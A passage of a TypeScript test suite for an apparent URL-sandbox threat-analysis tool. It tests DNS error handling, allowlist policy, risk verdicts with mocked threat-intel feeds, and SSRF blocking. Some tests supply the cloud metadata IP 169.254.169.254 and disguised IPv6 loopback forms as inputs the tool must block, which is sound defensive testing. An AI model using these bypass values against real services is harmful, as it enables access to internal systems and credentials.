  await runTest('54. Stage 5C-4: Distinct ENODATA, NXDOMAIN, timeout, resolver error, and SSRF IP blocking', async () => {
    assert.equal(classifyDnsError(makeDnsErr('ENODATA')).status, 'enodata');
    assert.equal(classifyDnsError(makeDnsErr('NXDOMAIN')).status, 'nxdomain');
    assert.equal(classifyDnsError(makeDnsErr('ENOTFOUND')).status, 'nxdomain');
    assert.equal(classifyDnsError(makeDnsErr('ETIMEOUT')).status, 'timeout');
    assert.equal(classifyDnsError(makeDnsErr('SERVFAIL')).status, 'resolver_error');

    const target = validateAndNormalizeSandboxUrl('https://nonexistent.example.org/').target!;

    // Case A: NXDOMAIN on A and AAAA -> status 'error', outcome 'nxdomain'
    const nxOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => {
          throw makeDnsErr('NXDOMAIN');
        },
        resolve6: async () => {
          throw makeDnsErr('NXDOMAIN');
        },
      },
    });
    assert.equal(nxOut.module.status, 'error');
    assert.equal(nxOut.module.metadata?.dnsInspectionOutcome, 'nxdomain');
    assert.equal(nxOut.resolvedIps.length, 0);

    // Case B: Timeout on A and AAAA -> status 'error', outcome 'timeout'
    const timeoutOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsTimeoutMs: 40,
      dnsResolver: {
        resolve4: () => new Promise(() => {}),
        resolve6: () => new Promise(() => {}),
      },
    });
    assert.equal(timeoutOut.module.status, 'error');
    assert.equal(timeoutOut.module.metadata?.dnsInspectionOutcome, 'timeout');

    // Case C: Resolver SERVFAIL -> status 'error', outcome 'resolver_error'
    const servfailOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => {
          throw makeDnsErr('SERVFAIL');
        },
        resolve6: async () => {
          throw makeDnsErr('SERVFAIL');
        },
      },
    });
    assert.equal(servfailOut.module.status, 'error');
    assert.equal(servfailOut.module.metadata?.dnsInspectionOutcome, 'resolver_error');

    // Case D: SSRF private IP resolved via A record -> status 'blocked', resolvedIps emptied
    const ssrfOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['169.254.169.254'],
      },
    });
    assert.equal(ssrfOut.module.status, 'blocked');
    assert.equal(ssrfOut.module.metadata?.dnsInspectionOutcome, 'blocked_ssrf_ip');
    assert.equal(ssrfOut.resolvedIps.length, 0);
  });

  // 55. Accurate module completion semantics: policy-disabled vs allowlist-blocked vs partial DNS
  await runTest('55. Stage 5C-4: Module completion distinguishes policy-disabled, allowlist-blocked, partial DNS, and completed DNS', async () => {
    const target = validateAndNormalizeSandboxUrl('https://check.example.org/').target!;

    // Policy globally disabled -> unavailable
    const disabledOut = await runDomainIntelligenceModule({
      target,
      policy: { ...LIVE_TEST_POLICY, liveInspectionEnabled: false },
      internalIndicators: [],
    });
    assert.equal(disabledOut.module.status, 'unavailable');
    assert.equal(disabledOut.module.metadata?.dnsInspectionOutcome, 'disabled_by_policy');

    // Policy enabled but domain outside allowlist -> blocked
    const allowlistBlockedOut = await runDomainIntelligenceModule({
      target,
      policy: { ...LIVE_TEST_POLICY, allowedDomains: ['approved-only.example.net'] },
      internalIndicators: [],
    });
    assert.equal(allowlistBlockedOut.module.status, 'blocked');
    assert.equal(allowlistBlockedOut.module.metadata?.dnsInspectionOutcome, 'blocked_by_allowlist');

    // Partial DNS: A succeeds, but TXT/CAA timed out -> status 'partial', outcome 'partial_dns'
    const partialOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: {
        resolve4: async () => ['93.184.216.34'],
        resolve6: async () => {
          throw makeDnsErr('ENODATA');
        },
        resolveTxt: async () => {
          throw makeDnsErr('ETIMEOUT');
        },
        resolveCaa: async () => {
          throw makeDnsErr('SERVFAIL');
        },
      },
    });
    assert.equal(partialOut.module.status, 'partial');
    assert.equal(partialOut.module.metadata?.dnsInspectionOutcome, 'partial_dns');
    assert.ok((partialOut.module.metadata?.supplementalFailuresCount as number) >= 2);
  });

  // 56. Risk-engine & orchestrator benign eligibility (with clean DNS sans RDAP vs incomplete evidence)
  await runTest('56. Stage 5C-4: Completed DNS without RDAP supports benign verdict with full evidence, never from DNS alone', async () => {
    const target = validateAndNormalizeSandboxUrl('https://docs.example.org/').target!;
    const nowMs = Date.now();
    const now = new Date(nowMs).toISOString();
    const certValidFrom = new Date(nowMs - 30 * 24 * 60 * 60 * 1000).toISOString();
    const certValidTo = new Date(nowMs + 180 * 24 * 60 * 60 * 1000).toISOString();

    const cleanResolver: DnsRecordResolver = {
      resolve4: async () => ['93.184.216.34'],
      resolve6: async () => {
        throw makeDnsErr('ENODATA');
      },
      resolveCname: async () => {
        throw makeDnsErr('ENODATA');
      },
      resolveMx: async () => [{ exchange: 'mail.docs.example.org', priority: 10 }],
      resolveNs: async () => ['ns1.docs.example.org'],
      resolveTxt: async (h) =>
        h.startsWith('_dmarc.')
          ? [['v=DMARC1; p=reject']]
          : [['v=spf1 ip4:93.184.216.34 -all']],
      resolveCaa: async () => [{ critical: 0, issue: 'letsencrypt.org' }],
    };

    const domOut = await runDomainIntelligenceModule({
      target,
      policy: LIVE_TEST_POLICY,
      internalIndicators: [],
      dnsResolver: cleanResolver,
    });
    assert.equal(domOut.module.status, 'completed');

    // Case A: Normal DNS records ALONE must NEVER produce a 'benign' verdict
    const dnsAloneRisk = calculateSandboxRiskAssessment({
      modules: [domOut.module],
      findings: domOut.module.findings,
      providerResults: [],
    });
    assert.equal(dnsAloneRisk.score, 0);
    assert.equal(
      dnsAloneRisk.verdict,
      'inconclusive',
      'Normal DNS records alone must never produce a benign verdict',
    );
    assert.ok(dnsAloneRisk.missingEvidence.length >= 5);

    // Case B: Full end-to-end orchestrator run with clean DNS (no RDAP), valid TLS, hardened HTML, clean IP, clean external TI -> benign!
    let clockMs = nowMs;
    const cleanRegistry = new ExternalThreatIntelRegistry({
      cacheTtlMs: 5 * 60 * 1000,
      nowFn: () => clockMs,
      minIntervalOverrides: { virustotal: 0, abuseipdb: 0, urlhaus: 0, alienvault_otx: 0 },
      apiKeyOverrides: {
        virustotal: 'test-vt',
        abuseipdb: 'test-abuse',
        urlhaus: 'test-uh',
        alienvault_otx: 'test-otx',
      },
      fetchFn: async (input) => {
        const url = String(input);
        if (url.includes('virustotal.com')) {
          return jsonResponse({
            data: { attributes: { last_analysis_stats: { malicious: 0, suspicious: 0, harmless: 65 } } },
          });
        }
        if (url.includes('abuseipdb.com')) {
          return jsonResponse({
            data: { abuseConfidenceScore: 0, totalReports: 0, isp: 'Example Clean ISP' },
          });
        }
        if (url.includes('urlhaus-api.abuse.ch')) {
          return jsonResponse({ query_status: 'no_results' });
        }
        return jsonResponse({ pulse_info: { count: 0 } });
      },
    });

    const cleanInv = await executeSandboxInvestigation({
      investigation: {
        id: 'SBX-INV-5C4-BENIGN',
        target,
        status: 'queued',
        verdict: 'pending',
        createdAt: now,
        updatedAt: now,
        completedAt: null,
        createdByAnalystId: 'ANL-1',
        createdByAnalystName: 'Test Analyst',
        origin: 'LOCAL_TELEMETRY',
        isSimulated: false,
        inspectionMode: 'controlled_live',
        modules: [],
        findings: [],
        evidence: [],
        providerResults: [],
        riskAssessment: null,
        aiAnalysis: null,
        report: null,
        linkedIncidentId: null,
        linkedEventIds: [],
        linkedIndicatorIds: [],
        notes: [],
      },
      internalIndicators: [],
      internalEvents: [],
      internalDetections: [],
      internalIncidents: [],
      providerRegistry: cleanRegistry,
      allowExternalProviders: true,
      allowAiAnalysis: false,
      policy: LIVE_TEST_POLICY,
      dnsLookup: async () => [{ address: '93.184.216.34', family: 4 }],
      dnsResolver: cleanResolver,
      transport: async () => ({
        statusCode: 200,
        headers: {
          'content-type': 'text/html; charset=utf-8',
          'strict-transport-security': 'max-age=31536000; includeSubDomains',
          'content-security-policy': "default-src 'self'",
          'x-frame-options': 'DENY',
          'x-content-type-options': 'nosniff',
        },
        bodyText: '<html><head><title>Documentation</title></head><body>Hello world</body></html>',
        bytesRead: 74,
        contentType: 'text/html; charset=utf-8',
        binarySkipped: false,
      }),
      tlsProbe: async () =>
        makeMockTlsSummary({
          subjectCN: 'docs.example.org',
          subjectAltNames: ['DNS:docs.example.org'],
          validFrom: certValidFrom,
          validTo: certValidTo,
        }),
    });

    const domainMod = cleanInv.modules.find((m) => m.moduleId === 'domain_intelligence')!;
    assert.equal(domainMod.status, 'completed');
    assert.equal(cleanInv.status, 'completed');
    assert.equal(cleanInv.riskAssessment?.score, 0);
    assert.equal(cleanInv.verdict, 'benign');
    assert.ok(
      cleanInv.riskAssessment?.limitations.some((l) => l.includes('WHOIS/RDAP')),
      'Optional WHOIS/RDAP unavailability must still be reported transparently in limitations',
    );
  });

  // 57. Stage 5C-5: Canonical expanded IPv6 SSRF blocking (non-canonical IPv4-mapped, SIIT ::ffff:0:0/96, deprecated ::/96)
  await runTest('57. Stage 5C-5: Non-canonical IPv4-mapped, SIIT IPv4-translated, and deprecated IPv4-compatible IPv6 are blocked', async () => {
    const nonCanonicalMapped = classifyIpAddress('0::ffff:127.0.0.1');
    assert.equal(nonCanonicalMapped.valid, true);
    assert.equal(nonCanonicalMapped.blockedForOutbound, true);

    const siitTranslated = classifyIpAddress('::ffff:0:127.0.0.1');
    assert.equal(siitTranslated.valid, true);
    assert.equal(siitTranslated.blockedForOutbound, true);

    const siitUrl = validateAndNormalizeSandboxUrl('http://[::ffff:0:127.0.0.1]/');
    assert.equal(siitUrl.valid, false);
    assert.equal(siitUrl.errorCode, 'BLOCKED_HOST_OR_IP');

    const deprecatedCompat = classifyIpAddress('0:0:0:0:0:0:7f00:1');
    assert.equal(deprecatedCompat.valid, true);
    assert.equal(deprecatedCompat.blockedForOutbound, true);

    const publicV6 = classifyIpAddress('2606:4700:4700::1111');
    assert.equal(publicV6.valid, true);
    assert.equal(publicV6.blockedForOutbound, false);
  });

  const passedCount = results.filter((r) => r.passed).length;
  const failedCount = results.filter((r) => !r.passed).length;
  console.log(`\nSummary: ${passedCount}/${results.length} passed, ${failedCount} failed.\n`);
  if (failedCount > 0) {
    process.exit(1);
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
